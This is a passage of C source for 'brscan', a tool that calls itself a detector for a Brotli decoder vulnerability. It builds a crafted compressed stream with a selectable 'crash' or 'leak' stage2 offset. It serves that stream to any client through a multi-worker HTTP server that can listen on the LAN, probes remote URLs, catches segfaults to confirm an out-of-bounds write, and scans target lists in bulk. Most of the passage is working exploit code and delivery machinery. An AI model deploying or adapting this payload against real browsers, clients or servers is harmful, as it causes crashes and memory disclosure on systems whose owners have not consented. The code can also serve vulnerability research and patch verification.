    int port = wa->port;
    int id = wa->id;
    free(wa);

    if (init_worker_pool() < 0) {
        perror("init_worker_pool");
        exit(1);
    }

    epfd = epoll_create1(EPOLL_CLOEXEC);
    hold_tfd = timerfd_create(CLOCK_MONOTONIC, TFD_NONBLOCK | TFD_CLOEXEC);
    if (epfd < 0 || hold_tfd < 0) {
        perror("epoll/timerfd");
        exit(1);
    }

    // spare descriptor, so a run out of descriptors can still be accepted and dropped
    int idle_fd = open("/dev/null", O_RDONLY | O_CLOEXEC);

    int ls = listen_socket(port);
    if (ls < 0) {
        perror("listen");
        exit(1);
    }

    struct epoll_event ev_ls  = { .events = EPOLLIN, .data.ptr = &tag_listen };
    struct epoll_event ev_tfd = { .events = EPOLLIN, .data.ptr = &tag_timer  };
    epoll_ctl(epfd, EPOLL_CTL_ADD, ls, &ev_ls);
    epoll_ctl(epfd, EPOLL_CTL_ADD, hold_tfd, &ev_tfd);

    logf_("worker %d on :%d\n", id, port);

    struct epoll_event evs[512];
    int64_t last_sweep = nowms();

    while (!g_stop) {
        int n = epoll_wait(epfd, evs, 512, 500);
        if (n < 0) {
            if (errno == EINTR) continue;
            perror("epoll_wait");
            break;
        }
        int64_t t = nowms();

        for (int i = 0; i < n; i++) {
            void *ptr = evs[i].data.ptr;

            if (ptr == &tag_listen) {
                // a SYN flood should not keep us from the timer and send paths
                for (int burst = 0; burst < 64; burst++) {
                    int fd = accept4(ls, NULL, NULL, SOCK_NONBLOCK | SOCK_CLOEXEC);
                    if (fd < 0) {
                        if (errno == EMFILE && idle_fd >= 0) {
                            close(idle_fd);
                            idle_fd = accept4(ls, NULL, NULL, SOCK_CLOEXEC);
                            if (idle_fd >= 0) close(idle_fd);
                            idle_fd = open("/dev/null", O_RDONLY | O_CLOEXEC);
                        }
                        break;
                    }
                    struct client *nc = alloc_client();
                    if (!nc) {
                        close(fd);
                        continue;
                    }
                    int nodelay = 1;
                    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &nodelay, sizeof nodelay);
                    nc->fd = fd;
                    nc->state = ST_READING;
                    nc->evmask = EPOLLIN;
                    nc->last_active = t;

                    struct sockaddr_storage peer;
                    socklen_t pl = sizeof peer;
                    if (!getpeername(fd, (struct sockaddr *)&peer, &pl))
                        getnameinfo((struct sockaddr *)&peer, pl,
                                    nc->ip, sizeof nc->ip, NULL, 0,
                                    NI_NUMERICHOST);

                    nc->slot = nclients;
                    active_clients[nclients++] = nc;
                    __atomic_fetch_add(&total_conns, 1, __ATOMIC_RELAXED);

                    struct epoll_event ne = { .events = EPOLLIN, .data.ptr = nc };
                    epoll_ctl(epfd, EPOLL_CTL_ADD, fd, &ne);
                }
                continue;
            }

            if (ptr == &tag_timer) {
                flush_hold_queue(t);
                continue;
            }

            struct client *c = ptr;

            if (evs[i].events & (EPOLLERR | EPOLLHUP)) {
                drop(c);
                continue;
            }

            if (c->state == ST_READING && (evs[i].events & EPOLLIN)) {
                for (;;) {
                    size_t space = sizeof c->in - 1 - c->in_len;
                    if (space == 0) {
                        queue_reply(c, "431 Request Header Fields Too Large",
                                    "text/plain", "", 0, 1);
                        break;
                    }
                    ssize_t r = recv(c->fd, c->in + c->in_len, space, 0);
                    if (r > 0) {
                        c->in_len += (size_t)r;
                        c->in[c->in_len] = '\0';
                        c->last_active = t;
                        if (memmem(c->in, c->in_len, "\r\n\r\n", 4)) {
                            route(c, c->in, c->in_len);
                            break;
                        }
                        continue;
                    }
                    if (r == 0) {
                        drop(c);
                        break;
                    }
                    if (errno == EINTR) continue;
                    if (errno == EAGAIN || errno == EWOULDBLOCK) break;
                    drop(c);
                    break;
                }
                continue;
            }

            if (!(evs[i].events & EPOLLOUT)) continue;

            if (c->state == ST_REPLY) {
                int r = push_out(c);
                if (r == 0) {
                    if (c->close_after) {
                        drop(c);
                    } else {
                        c->state = ST_READING;
                        watch(c, EPOLLIN);
                    }
                } else if (r < 0) {
                    drop(c);
                }
            } else if (c->state == ST_BODY1) {
                int r = step_body1(c);
                if (r == 0) {
                    set_cork(c->fd, 0);
                    watch(c, 0);
                    hold_enqueue(c, t + c->hold_ms);
                } else if (r < 0) {
                    drop(c);
                }
            } else if (c->state == ST_BODY2) {
                int r = step_body2(c);
                if (r == 1) {
                    c->tail_wait = 1;
                    watch(c, 0);
                    hold_enqueue(c, t + c->tail_ms);
                } else if (r == 0) {
                    memcpy(c->out, "0\r\n\r\n", 5);
                    c->out_pos = 0;
                    c->out_len = 5;
                    c->state = ST_FINAL_CHUNK;
                    int fr = push_out(c);
                    if (fr < 0) {
                        drop(c);
                    } else if (fr == 0) {
                        c->state = ST_READING;
                        watch(c, EPOLLIN);
                    }
                } else if (r < 0) {
                    drop(c);
                }
            } else if (c->state == ST_FINAL_CHUNK) {
                int r = push_out(c);
                if (r == 0) {
                    c->state = ST_READING;
                    watch(c, EPOLLIN);
                } else if (r < 0) {
                    drop(c);
                }
            }
        }

        if (t - last_sweep >= 1000) {
            last_sweep = t;
            for (int i = nclients - 1; i >= 0; i--) {
                struct client *c = active_clients[i];
                if (!c->in_hold && (t - c->last_active) > IDLE_MS) {
                    drop(c);
                }
            }
        }
    }

    while (nclients > 0) drop(active_clients[nclients - 1]);
    close(ls);
    if (idle_fd >= 0) close(idle_fd);
    close(hold_tfd);
    close(epfd);
    return NULL;
}

/* ------------------- stream builder: sealed memfd or plain file ---------- */

struct bitw {
    uint8_t *data;
    size_t len;
    size_t cap;
    uint32_t acc;
    int nibble;
};

static int bw_init(struct bitw *w) {
    w->cap = 1 << 20;
    w->data = malloc(w->cap);
    if (!w->data) return -1;
    w->len = 0;
    w->acc = 0;
    w->nibble = 0;
    return 0;
}

static int bw_grow(struct bitw *w, size_t need) {
    while (w->len + need > w->cap) {
        size_t next = w->cap * 2;
        uint8_t *p = realloc(w->data, next);
        if (!p) return -1;
        w->data = p;
        w->cap = next;
    }
    return 0;
}

static int bw_bits(struct bitw *w, uint32_t v, int n) {
    for (int i = 0; i < n; i++) {
        w->acc |= ((v >> i) & 1u) << w->nibble;
        if (++w->nibble == 8) {
            if (bw_grow(w, 1) < 0) return -1;
            w->data[w->len++] = (uint8_t)w->acc;
            w->acc = 0;
            w->nibble = 0;
        }
    }
    return 0;
}

static int bw_raw(struct bitw *w, const uint8_t *v, size_t n) {
    if (bw_grow(w, n) < 0) return -1;
    memcpy(w->data + w->len, v, n);
    w->len += n;
    return 0;
}

static ssize_t bw_flush(struct bitw *w) {
    if (w->nibble) {
        if (bw_grow(w, 1) < 0) return -1;
        w->data[w->len++] = (uint8_t)w->acc;
        w->acc = 0;
        w->nibble = 0;
    }
    return (ssize_t)w->len;
}

static int nbits(uint32_t v) {
    int c = 0;
    while (v) {
        c++;
        v >>= 1;
    }
    return c;
}

static void bw_simple(struct bitw *w, int alpha, int sym) {
    bw_bits(w, 1, 2);
    bw_bits(w, 0, 2);
    bw_bits(w, (uint32_t)sym, nbits((uint32_t)alpha - 1));
}

static void bw_varuint8(struct bitw *w, uint32_t v) {
    if (!v) {
        bw_bits(w, 0, 1);
        return;
    }
    bw_bits(w, 1, 1);
    if (v == 1) {
        bw_bits(w, 0, 3);
        return;
    }
    int width = nbits(v) - 1;
    bw_bits(w, (uint32_t)width, 3);
    bw_bits(w, v - (1u << width), width);
}

static uint8_t STAGE2[127] = {
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x08, 0x00, 0x00, 0x00, 0xff,
    0x28, 0x00, 0x00, 0xff, 0xff, 0xff, 0x7f, 0xff, 0xff, 0xff, 0x7f, 0xff,
    0xff, 0x7f, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

// stage2[11..14] is the destination offset used by the backward copy
static int set_variant(const char *name) {
    uint8_t d0;
    if (!strcmp(name, "crash")) d0 = 0x00;
    else if (!strcmp(name, "leak")) d0 = 0xff;
    else return -1;
    variant_name = strcmp(name, "crash") ? "leak" : "crash";
    STAGE2[11] = d0;
    STAGE2[12] = 0x28;
    STAGE2[13] = 0;
    STAGE2[14] = 0;
    return 0;
}

static int build_stream(struct bitw *out_w) {
    const int cmdsym = 130, distsym = 184;
    const unsigned long long ncmds = 1ull << 24;

    if (bw_init(out_w) < 0) return -1;
    bw_bits(out_w, 1, 1);
    bw_bits(out_w, 0, 3);
    bw_bits(out_w, 13 - 8, 3);
    bw_bits(out_w, 0, 1);
    bw_bits(out_w, 2, 2);
    bw_bits(out_w, 0xFFFFFF, 24);
    bw_bits(out_w, 0, 1);
    bw_varuint8(out_w, 0);
    bw_varuint8(out_w, 1);
    bw_simple(out_w, 4, 0);
    bw_simple(out_w, 26, 25);
    bw_bits(out_w, 0xFFFFFF, 24);
    bw_varuint8(out_w, 0);
    bw_bits(out_w, 3, 6);
    bw_bits(out_w, 0, 2);
    bw_varuint8(out_w, 0);
    bw_varuint8(out_w, 0);
    bw_simple(out_w, 256, 0);
    bw_simple(out_w, 704, cmdsym);
    bw_simple(out_w, 704, cmdsym);
    bw_simple(out_w, 400, distsym);

    unsigned long long done = 0;
    while (out_w->nibble && done < ncmds) {
        if (bw_bits(out_w, 0, 11) < 0) return -1;
        done++;
    }

    struct bitw pat;
    if (bw_init(&pat) < 0) return -1;
    for (int i = 0; i < 8; i++) bw_bits(&pat, 0, 11);
    ssize_t patlen = bw_flush(&pat);
    if (patlen < 0) {
        free(pat.data);
        return -1;
    }

    unsigned long long whole = (ncmds - done) / 8;
    unsigned long long tail  = (ncmds - done) % 8;
    for (unsigned long long i = 0; i < whole; i++) {
        if (bw_raw(out_w, pat.data, (size_t)patlen) < 0) {
            free(pat.data);
            return -1;
        }
    }
    free(pat.data);

    for (unsigned long long i = 0; i < tail; i++) {
        if (bw_bits(out_w, 0, 11) < 0) return -1;
    }
    if (bw_flush(out_w) < 0) return -1;
    return 0;
}

static int write_all_fd(int fd, const void *buf, size_t n) {
    const uint8_t *p = buf;
    while (n > 0) {
        ssize_t w = write(fd, p, n);
        if (w > 0) {
            p += (size_t)w;
            n -= (size_t)w;
            continue;
        }
        if (w < 0 && errno == EINTR) continue;
        return -1;
    }
    return 0;
}

// build straight into a sealed memfd, no intermediate file on disk
static int create_sealed_payload_memfd(void) {
    struct bitw w = {0};
    if (build_stream(&w) < 0) {
        free(w.data);
        return -1;
    }

    int fd = memfd_create("brscan_payload", MFD_CLOEXEC | MFD_ALLOW_SEALING);
    if (fd < 0) {
        free(w.data);
        return -1;
    }

    static const uint8_t pad[3] = {0, 0, 0};
    if (write_all_fd(fd, w.data, w.len) < 0 ||
        write_all_fd(fd, pad, sizeof pad) < 0 ||
        write_all_fd(fd, STAGE2, sizeof STAGE2) < 0) {
        close(fd);
        free(w.data);
        return -1;
    }

    payload_len = (off_t)(w.len + sizeof pad + sizeof STAGE2);
    stage1_len = (off_t)(w.len + sizeof pad);
    free(w.data);

    if (fcntl(fd, F_ADD_SEALS,
              F_SEAL_SHRINK | F_SEAL_GROW | F_SEAL_WRITE | F_SEAL_SEAL) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int make_payload(const char *out) {
    struct bitw w = {0};
    if (build_stream(&w) < 0) {
        fprintf(stderr, "out of memory while building the stream\n");
        free(w.data);
        return 1;
    }

    FILE *f = fopen(out, "wb");
    if (!f) {
        perror(out);
        free(w.data);
        return 1;
    }

    static const uint8_t pad[3] = {0, 0, 0};
    size_t s1 = w.len + sizeof pad;
    size_t total = s1 + sizeof STAGE2;

    int ok = (fwrite(w.data, 1, w.len, f) == w.len) &&
             (fwrite(pad, 1, sizeof pad, f) == sizeof pad) &&
             (fwrite(STAGE2, 1, sizeof STAGE2, f) == sizeof STAGE2);
    if (fclose(f) != 0) ok = 0;
    free(w.data);

    if (!ok) {
        perror("fwrite");
        return 1;
    }
    printf("wrote %s\nstage1 %zu, stage2 %zu, total %zu\n",
           out, s1, sizeof STAGE2, total);
    return 0;
}

/* --------------------------------- probe --------------------------------- */

struct http {
    int fd;
    uint8_t buf[65536];
    size_t pos;
    size_t len;
};

static size_t decoded_so_far;

static ssize_t available(struct http *h) {
    if (h->pos < h->len) return (ssize_t)(h->len - h->pos);
    for (;;) {
        if (probe_ms_left() == 0) {
            errno = ETIMEDOUT;
            return -2;
        }
        ssize_t n = read(h->fd, h->buf, sizeof h->buf);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return n;
        h->pos = 0;
        h->len = (size_t)n;
        return n;
    }
}

static int read_line(struct http *h, char *out, size_t cap) {
    size_t o = 0;
    for (;;) {
        if (available(h) <= 0) return -1;
        while (h->pos < h->len) {
            char ch = (char)h->buf[h->pos++];
            if (ch == '\n') {
                if (o > 0 && out[o - 1] == '\r') o--;
                out[o] = '\0';
                return (int)o;
            }
            if (o + 1 < cap) out[o++] = ch;
        }
    }
}

static int read_bytes(struct http *h, uint8_t *dst, size_t n) {
    while (n) {
        ssize_t have = available(h);
        if (have <= 0) return -1;
        size_t take = (size_t)have < n ? (size_t)have : n;
        memcpy(dst, h->buf + h->pos, take);
        h->pos += take;
        dst += take;
        n -= take;
    }
    return 0;
}

static void feed(BrotliDecoderState *st, const uint8_t *in, size_t n,
                 size_t *total, int *dec_err, int *limit_hit) {
    if (n == 0 || *dec_err != 0 || *limit_hit) return;

    uint8_t out[65536];
    size_t off = 0, prev_off = (size_t)-1;
    int stalled = 0;
    BrotliDecoderResult r = BROTLI_DECODER_RESULT_NEEDS_MORE_INPUT;

    while (!*dec_err && (off < n || r == BROTLI_DECODER_RESULT_NEEDS_MORE_OUTPUT)) {
        size_t in_avail = n - off;
        size_t out_avail = sizeof out;
        const uint8_t *in_ptr = in + off;
        uint8_t *out_ptr = out;

        r = BrotliDecoderDecompressStream(st, &in_avail, &in_ptr,
                                          &out_avail, &out_ptr, NULL);
        off = n - in_avail;
        if (r == BROTLI_DECODER_RESULT_NEEDS_MORE_OUTPUT &&
            out_avail == sizeof out && off == prev_off) {
            if (++stalled > 8) {
                *dec_err = ERR_STALL;
                return;
            }
        } else {
            stalled = 0;
        }
        prev_off = off;
        *total += sizeof out - out_avail;
        __atomic_store_n(&decoded_so_far, *total, __ATOMIC_RELAXED);
        if (*total > MAX_OUTPUT) {
            *limit_hit = 1;
            return;
        }

        if (r == BROTLI_DECODER_RESULT_ERROR) {
            *dec_err = (int)BrotliDecoderGetErrorCode(st);
            return;
        }
        if (r == BROTLI_DECODER_RESULT_SUCCESS) return;
        if (r == BROTLI_DECODER_RESULT_NEEDS_MORE_INPUT && off == n) break;
    }
}

static void sig_write_raw(int fd, const char *s, size_t n) {
    ssize_t unused = write(fd, s, n);
    (void)unused;
}

static void sig_write_size(int fd, size_t v) {
    char tmp[32];
    size_t i = sizeof tmp;
    if (v == 0) {
        tmp[--i] = '0';
    } else {
        while (v > 0) {
            tmp[--i] = (char)('0' + (v % 10));
            v /= 10;
        }
    }
    sig_write_raw(fd, tmp + i, sizeof tmp - i);
}

static void on_segv(int sig) {
    (void)sig;
    static const char pfx[]  = "decoded ";
    static const char mid[]  = " bytes, then the decoder died on a signal\n";
    static const char vuln[] = "=> vulnerable, out-of-bounds write past the buffer\n";
    static const char odd[]  = "=> inconclusive, crash before the trigger point\n";

    size_t n = __atomic_load_n(&decoded_so_far, __ATOMIC_RELAXED);
    sig_write_raw(1, pfx, sizeof pfx - 1);
    sig_write_size(1, n);
    sig_write_raw(1, mid, sizeof mid - 1);

    // a crash well before the block switch is some other bug, not this one
    if (n < CRASH_MIN) {
        sig_write_raw(1, odd, sizeof odd - 1);
        _exit(3);
    }
    sig_write_raw(1, vuln, sizeof vuln - 1);
    _exit(0);
}

static int parse_http_url(const char *url, char *host, size_t host_cap,
                          char *port_str, size_t port_cap,
                          const char **path_out, int *is_ipv6) {
    if (strncmp(url, "http://", 7) != 0) return -1;

    const char *p = url + 7;
    const char *slash = strchr(p, '/');
    *path_out = slash ? slash : "/";
    size_t auth_len = slash ? (size_t)(slash - p) : strlen(p);
    if (auth_len == 0) return -1;

    const char *h_start = p;
    size_t h_len = 0;
    const char *port_p = NULL;
    size_t port_len = 0;
    *is_ipv6 = 0;

    if (p[0] == '[') {
        const char *rb = memchr(p + 1, ']', auth_len - 1);
        if (!rb) return -1;
        *is_ipv6 = 1;
        h_start = p + 1;
        h_len = (size_t)(rb - h_start);
        size_t rest = auth_len - (size_t)((rb + 1) - p);
        if (rest > 0) {
            if (rb[1] != ':' || rest == 1) return -1;
            port_p = rb + 2;
            port_len = rest - 1;
        }
    } else {
        const char *colon = memchr(p, ':', auth_len);
        if (colon) {
            h_len = (size_t)(colon - p);
            port_p = colon + 1;
            port_len = auth_len - h_len - 1;
            if (port_len == 0) return -1;
        } else {
            h_len = auth_len;
        }
    }

    if (h_len == 0 || h_len >= host_cap) return -1;
    memcpy(host, h_start, h_len);
    host[h_len] = '\0';

    if (port_p) {
        if (port_len >= port_cap) return -1;
        for (size_t i = 0; i < port_len; i++) {
            if (port_p[i] < '0' || port_p[i] > '9') return -1;
        }
        memcpy(port_str, port_p, port_len);
        port_str[port_len] = '\0';
        long pv = strtol(port_str, NULL, 10);
        if (pv < 1 || pv > 65535) return -1;
    } else {
        snprintf(port_str, port_cap, "80");
    }
    return 0;
}

static int connect_timeout(int fd, const struct sockaddr *sa, socklen_t salen) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags < 0) return -1;
    if (fcntl(fd, F_SETFL, flags | O_NONBLOCK) < 0) return -1;

    int r = connect(fd, sa, salen);
    if (r < 0 && errno != EINPROGRESS) return -1;

    if (r < 0) {
        struct pollfd p = { .fd = fd, .events = POLLOUT };
        int left = probe_ms_left();
        if (left == 0) {
            errno = ETIMEDOUT;
            return -1;
        }
        do {
            r = poll(&p, 1, left);
        } while (r < 0 && errno == EINTR);
        if (r == 0) {
            probe_timed_out = 1;
            errno = ETIMEDOUT;
            return -1;
        }
        if (r < 0) return -1;

        int err = 0;
        socklen_t elen = sizeof err;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &elen) < 0) return -1;
        if (err) {
            errno = err;
            return -1;
        }
    }

    if (fcntl(fd, F_SETFL, flags & ~O_NONBLOCK) < 0) return -1;
    return 0;
}

static int check_url(const char *url) {
    char host[256], port_str[8];
    const char *path = NULL;
    int is_ipv6 = 0;

    if (parse_http_url(url, host, sizeof host, port_str, sizeof port_str,
                       &path, &is_ipv6) != 0) {
        fprintf(stderr, "bad url, http://host[:port]/path only\n");
        return 2;
    }

    probe_timed_out = 0;
    probe_deadline = nowms() + probe_timeout_ms;

    struct addrinfo hints;
    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;

    struct addrinfo *res = NULL;
    int gai = getaddrinfo(host, port_str, &hints, &res);
    if (gai != 0) {
        fprintf(stderr, "cannot resolve %s: %s\n", host, gai_strerror(gai));
        return 2;
    }

    int fd = -1;
    int last_errno = 0;
    for (struct addrinfo *ai = res; ai != NULL; ai = ai->ai_next) {
        fd = socket(ai->ai_family,
                    ai->ai_socktype | SOCK_NONBLOCK | SOCK_CLOEXEC,
                    ai->ai_protocol);
        if (fd < 0) {
            last_errno = errno;
            continue;
        }
        if (connect_timeout(fd, ai->ai_addr, ai->ai_addrlen) == 0) break;
        last_errno = errno;
        close(fd);
        fd = -1;
        if (probe_timed_out) break;
    }
    freeaddrinfo(res);

    if (fd < 0) {
        if (probe_timed_out) {
            fprintf(stderr, "connect: timed out after %d ms\n", probe_timeout_ms);
            return 3;
        }
        fprintf(stderr, "connect: %s\n", strerror(last_errno));
        return 2;
    }

    int left = probe_ms_left();
    if (left == 0) {
        fprintf(stderr, "timed out after %d ms\n", probe_timeout_ms);
        close(fd);
        return 3;
    }
    struct timeval tv = {
        .tv_sec = left / 1000,
        .tv_usec = (left % 1000) * 1000,
    };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);

    char host_hdr[300];
    int default_port = (strcmp(port_str, "80") == 0);
    int hl = is_ipv6
        ? (default_port
            ? snprintf(host_hdr, sizeof host_hdr, "[%s]", host)
            : snprintf(host_hdr, sizeof host_hdr, "[%s]:%s", host, port_str))
        : (default_port
            ? snprintf(host_hdr, sizeof host_hdr, "%s", host)
            : snprintf(host_hdr, sizeof host_hdr, "%s:%s", host, port_str));
    if (hl < 0 || (size_t)hl >= sizeof host_hdr) {
        fprintf(stderr, "host header too long\n");
        close(fd);
        return 2;
    }

    char req[1024];
    int rl = snprintf(req, sizeof req,
        "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: brscan\r\n"
        "Accept-Encoding: br\r\nConnection: close\r\n\r\n", path, host_hdr);
    if (rl < 0 || (size_t)rl >= sizeof req) {
        fprintf(stderr, "url too long\n");
        close(fd);
        return 2;
    }
    if (write_all_fd(fd, req, (size_t)rl) < 0) {
        perror("write");
        close(fd);
        return 2;
    }

    struct http h = { .fd = fd };
    char line[512];
    if (read_line(&h, line, sizeof line) < 0) {
        if (probe_timed_out) {
            fprintf(stderr, "timed out after %d ms\n", probe_timeout_ms);
            close(fd);
            return 3;
        }
        fprintf(stderr, "empty answer\n");
        close(fd);
        return 2;
    }
    if (strncmp(line, "HTTP/1.1 200", 12) != 0 &&
        strncmp(line, "HTTP/1.0 200", 12) != 0) {
        fprintf(stderr, "not 200: %s\n", line);
        close(fd);
        return 2;
    }

    int chunked = 0;
    long clen = -1;
    for (;;) {
        int r = read_line(&h, line, sizeof line);
        if (r < 0) {
            if (probe_timed_out) {
                fprintf(stderr, "timed out after %d ms\n", probe_timeout_ms);
                close(fd);
                return 3;
            }
            fprintf(stderr, "connection dropped while reading headers\n");
            close(fd);
            return 2;
        }
        if (r == 0) break;
        if (!strncasecmp(line, "transfer-encoding:", 18) && strcasestr(line, "chunked"))
            chunked = 1;
        else if (!strncasecmp(line, "content-length:", 15))
            clen = strtol(line + 15, NULL, 10);
    }

    BrotliDecoderState *st = BrotliDecoderCreateInstance(NULL, NULL, NULL);
    if (!st) {
        fprintf(stderr, "cannot create a brotli decoder\n");
        close(fd);
        return 2;
    }

    __atomic_store_n(&decoded_so_far, 0, __ATOMIC_RELAXED);

    static char altstack[65536];
    stack_t ss = { .ss_sp = altstack, .ss_size = sizeof altstack }, old_ss;
    int has_altstack = (sigaltstack(&ss, &old_ss) == 0);

    struct sigaction old_segv, old_bus, act;
    memset(&act, 0, sizeof act);
    act.sa_handler = on_segv;
    act.sa_flags = SA_ONSTACK | SA_NODEFER | SA_RESETHAND;
    sigaction(SIGSEGV, &act, &old_segv);
    sigaction(SIGBUS, &act, &old_bus);

    uint8_t buf[65536];
    size_t total = 0;
    int dec_err = 0;
    int io_err = 0;
    int limit_hit = 0;

    while (!dec_err && !io_err && !limit_hit) {
        if (chunked) {
            if (read_line(&h, line, sizeof line) < 0) {
                io_err = 1;
                break;
            }
            char *endp = NULL;
            unsigned long size = strtoul(line, &endp, 16);
            if (endp == line) {
                io_err = 1;
                break;
            }
            if (size == 0) break;

            while (size > 0 && !dec_err && !limit_hit) {
                size_t take = size < sizeof buf ? size : sizeof buf;
                if (read_bytes(&h, buf, take) < 0) {
                    io_err = 1;
                    break;
                }
                feed(st, buf, take, &total, &dec_err, &limit_hit);
                size -= take;
            }
            if (!dec_err && !io_err && read_line(&h, line, sizeof line) < 0) {
                io_err = 1;
                break;
            }
        } else if (clen >= 0) {
            if (clen == 0) break;
            size_t take = (size_t)clen < sizeof buf ? (size_t)clen : sizeof buf;
            if (read_bytes(&h, buf, take) < 0) {
                io_err = 1;
                break;
            }
            feed(st, buf, take, &total, &dec_err, &limit_hit);
            clen -= (long)take;
        } else {
            ssize_t n = available(&h);
            if (n < 0) {
                io_err = 1;
                break;
            }
            if (n == 0) break;
            feed(st, h.buf + h.pos, (size_t)n, &total, &dec_err, &limit_hit);
            h.pos += (size_t)n;
        }
    }

    BrotliDecoderDestroyInstance(st);
    sigaction(SIGSEGV, &old_segv, NULL);
    sigaction(SIGBUS, &old_bus, NULL);
    if (has_altstack) sigaltstack(&old_ss, NULL);
    close(fd);

    if (limit_hit) {
        fprintf(stderr, "output limit reached after %zu decoded bytes\n", total);
        return 3;
    }
    if (io_err) {
        if (probe_timed_out) {
            fprintf(stderr, "timed out after %d ms (%zu decoded bytes)\n",
                    probe_timeout_ms, total);
            return 3;
        }
        fprintf(stderr, "connection dropped after %zu decoded bytes\n", total);
        return 2;
    }

    printf("decoded %zu", total);
    if (dec_err < 0 && dec_err != ERR_STALL) {
        printf(", brotli code %d (%s)", dec_err,
               BrotliDecoderErrorString((BrotliDecoderErrorCode)dec_err));
    }
    printf("\n");

    if (dec_err == ERR_BLOCK_SWITCH) {
        printf("=> patched, block switch rejected\n");
        return 1;
    }
    if (total >= (size_t)VULNLEN - VULNTOL) {
        printf("=> vulnerable, body length gave it away\n");
        return 0;
    }
    if (dec_err == ERR_STALL) {
        printf("=> error, decoder made no progress\n");
        return 3;
    }
    printf("=> not our stream\n");
    return 1;
}

/* --------------------- entry point, fd limit, clean shutdown ------------- */

static void on_stop_signal(int sig) {
    (void)sig;
    g_stop = 1;
}

static void raise_nofile_limit(rlim_t want) {
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) != 0) return;
    if (rl.rlim_cur >= want) return;
    rlim_t target = want;
    if (rl.rlim_max != RLIM_INFINITY && target > rl.rlim_max)
        target = rl.rlim_max;
    if (target > rl.rlim_cur) {
        rl.rlim_cur = target;
        if (setrlimit(RLIMIT_NOFILE, &rl) != 0) {
            logf_("warning: cannot raise RLIMIT_NOFILE to %lu\n",
                  (unsigned long)target);
        }
    }
}

static long json_long(const char *line, const char *key) {
    char pat[64];
    snprintf(pat, sizeof pat, "\"%s\":", key);
    const char *p = strstr(line, pat);
    if (!p) return -1;
    p += strlen(pat);
    char *end;
    errno = 0;
    long v = strtol(p, &end, 10);
    return errno || end == p ? -1 : v;
}

static void json_str(const char *line, const char *key, char *out, size_t cap) {
    char pat[64];
    snprintf(pat, sizeof pat, "\"%s\":\"", key);
    out[0] = 0;
    const char *p = strstr(line, pat);
    if (!p) return;
    p += strlen(pat);
    size_t o = 0;
    while (*p && *p != '"' && o + 1 < cap) {
        if (*p == '\\' && p[1]) p++;
        out[o++] = *p++;
    }
    out[o] = 0;
}

struct repvar {
    char v[128];
    unsigned long vuln, other;
};

static int report_main(int argc, char **argv) {
    unsigned long probes = 0, verdicts = 0, vuln = 0, other = 0, errs = 0;
    struct repvar vars[64];
    size_t nvars = 0;

    for (int a = 0; a < argc; a++) {
        FILE *f = strcmp(argv[a], "-") ? fopen(argv[a], "r") : stdin;
        if (!f) {
            perror(argv[a]);
            return 1;
        }
        char *line = NULL;
        size_t cap = 0;
        while (getline(&line, &cap, f) > 0) {
            if (strstr(line, "\"event\":\"probe\"")) probes++;
            if (!strstr(line, "\"event\":\"verdict\"")) continue;
            verdicts++;
            int bad = json_long(line, "vuln") == 1;
            if (bad) vuln++; else other++;
            if (json_long(line, "err") == 1) errs++;
            char v[128];
            json_str(line, "variant", v, sizeof v);
            if (!*v) snprintf(v, sizeof v, "-");
            size_t k = 0;
            while (k < nvars && strcmp(vars[k].v, v)) k++;
            if (k == nvars && nvars < sizeof vars / sizeof *vars) {
                snprintf(vars[nvars].v, sizeof vars[nvars].v, "%s", v);
                nvars++;
            }
            if (k < nvars) {
                if (bad) vars[k].vuln++; else vars[k].other++;
            }
        }
        free(line);
        if (f != stdin) fclose(f);
    }

    printf("probes %lu, verdicts %lu\n", probes, verdicts);
    printf("vulnerable %lu, other %lu, errors %lu\n", vuln, other, errs);
    if (nvars) {
        printf("variants:\n");
        for (size_t k = 0; k < nvars; k++)
            printf("  %-40s %lu vuln, %lu other\n", vars[k].v, vars[k].vuln, vars[k].other);
    }
    return 0;
}

static void usage(FILE *f) {
    fprintf(f,
        "brscan %s - CVE-2026-111497 detector\n\n"
        "  brscan gen [--variant crash|leak] <payload.bin>\n"
        "  brscan serve [options] [payload|-] [port] [workers]\n"
        "  brscan probe [options] <url>\n"
        "  brscan scan <targets.txt> [-o out.jsonl] [-c n] [--rate n] [--timeout s] [--resume]\n"
        "  brscan report <serve.jsonl> [more.jsonl...]\n\n"
        "serve options:\n"
        "  --bind ADDR      listen address, default :: (dual stack)\n"
        "  --lan            listen on 0.0.0.0 and print the LAN links\n"
        "  --port N         port, default 8088\n"
        "  --workers N      worker threads\n"
        "  --hold MS        pause after stage1, default 40\n"
        "  --tail MS        pause between tail chunks, default 20\n"
        "  --trust-proxy    take the client ip from X-Forwarded-For\n"
        "  --variant NAME   stage2 offset: crash (0x2800) or leak (0x28ff, default)\n"
        "  --json-log FILE  append probe and verdict events as JSON lines\n\n"
        "probe options:\n"
        "  --timeout MS     whole probe deadline, default 30000\n"
